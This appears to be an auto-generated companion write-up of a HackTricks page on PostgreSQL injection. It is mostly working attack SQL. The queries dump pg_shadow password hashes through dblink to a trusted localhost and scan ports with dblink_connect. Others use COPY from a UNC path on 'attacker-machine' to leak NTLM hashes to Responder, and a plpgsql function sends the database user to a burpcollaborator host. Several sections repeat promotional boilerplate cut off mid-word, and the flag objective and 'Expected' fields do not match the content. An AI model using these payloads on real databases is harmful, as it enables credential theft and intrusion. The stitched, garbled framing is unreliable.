# network privesc port scanner and ntlm chanllenge response disclosure

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E46FE0AA23A328AE`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/sql-injection/postgresql-injection/network-privesc-port-scanner-and-ntlm-chanllenge-response-disclosure.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/postgresql-injection/network-privesc-port-scanner-and-ntlm-chanllenge-response-disclosure.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos. Find more information about these attacks in the original paper. Since PostgreSQL 9.1, installation of additional modules is simple. Registered extensions like dblink can be installed with CREATE EXTENSION: Once you have dblink loaded you could be able to perform some interesting tricks:

## Concept

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos. Find more information about these attacks in the original paper. Since PostgreSQL 9.1, installation of additional modules is simple. Registered extensions like dblink can be installed with CREATE EXTENSION: Once you have dblink loaded you could be able to perform some interesting tricks:

## Objective

Reproduce the documented solution for network privesc port scanner and ntlm chanllenge response disclosure and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Privilege Escalation
- Port Scanning
- UNC path - NTLM hash disclosure
- UNC path - NTLM hash disclosure (command 2)

## Tools

burpsuite, file, responder

## Phases

### privilege_escalation: Privilege Escalation

The file pg_hba.conf could be bad configured allowing connections from localhost as any user without needing to know the password. This file could be typically found in /etc/postgresql/12/main/pg_hba.conf and a bad configuration looks like: _Note that this configuration is commonly used to modify the password of a db user when the admin forget it, so sometimes you may find it._\ _Note also that the file pg\_hba.conf is readable only by postgres user and group and writable only by postgres user._

Documented artifact:
SELECT * FROM dblink('host=127.0.0.1
                          user=postgres
                          dbname=postgres',
                         'SELECT datname FROM pg_database')
                      RETURNS (result TEXT);

SELECT * FROM dblink('host=127.0.0.1
                          user=postgres
                          dbname=postgres',
                         'select usename, passwd from pg_shadow')
                      RETURNS (result1 TEXT, result2 TEXT);

**Expected:** local    all    all    trust
...
host    all     all     127.0.0.1/32    trust

### recon: Port Scanning

Abusing dblink_connect you could also search open ports. If that function doesn't work you should try to use dblink_connect_u() as the documentation says that dblink_connect_u() is identical to dblink_connect(), except that it will allow non-superusers to connect using any authentication method_. Note that before being able to use dblink_connect or dblink_connect_u you may need to execute:

Documented artifact:
SELECT * FROM dblink_connect('host={target_ip}
                                  port=443
                                  user=name
                                  password=<REDACTED_SECRET>
                                  dbname=abc
                                  connect_timeout=10');
//Different response
// Port closed
RROR:  could not establish connection
DETAIL:  could not connect to server: Connection refused
	Is the server running on host "127.0.0.1" and accepting
	TCP/IP connections on port 4444?

// Port Filtered/Timeout
ERROR:  could not establish connection
DETAIL:  timeout expired

// Accessing HTTP server
ERROR:  could not establish connection
DETAIL:  timeout expired

// Accessing HTTPS server
ERROR:  could not establish connection
DETAIL:  received invalid response to SSL negotiation:

**Expected:** CREATE extension dblink;

**Fallback:** If that function doesn't work you should try to use dblink_connect_u() as the documentation says that dblink_connect_u() is identical to dblink_connect(), except that it will allow non-superusers to connect using any authentication method_.

### analysis: UNC path - NTLM hash disclosure

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks C

Documented artifact:
-- can be used to leak hashes to Responder/equivalent
CREATE TABLE test();
COPY test FROM E'\\\\attacker-machine\\footestbar.txt';

### analysis: UNC path - NTLM hash disclosure (command 2)

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks C

Documented artifact:
-- to extract the value of user and send it to Burp Collaborator
CREATE TABLE test(retval text);
CREATE OR REPLACE FUNCTION testfunc() RETURNS VOID AS $$ 
DECLARE sqlstring TEXT;
DECLARE userval TEXT;
BEGIN 
SELECT INTO userval (SELECT user);
sqlstring := E'COPY test(retval) FROM E\'\\\\\\\\'||userval||E'.xxxx.burpcollaborator.net\\\\test.txt\'';
EXECUTE sqlstring;
END;
$$ LANGUAGE plpgsql SECURITY DEFINER;
SELECT testfunc();

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/sql-injection/postgresql-injection/network-privesc-port-scanner-and-ntlm-chanllenge-response-disclosure.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/sql-injection/postgresql-injection/network-privesc-port-scanner-and-ntlm-chanllenge-response-disclosure.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
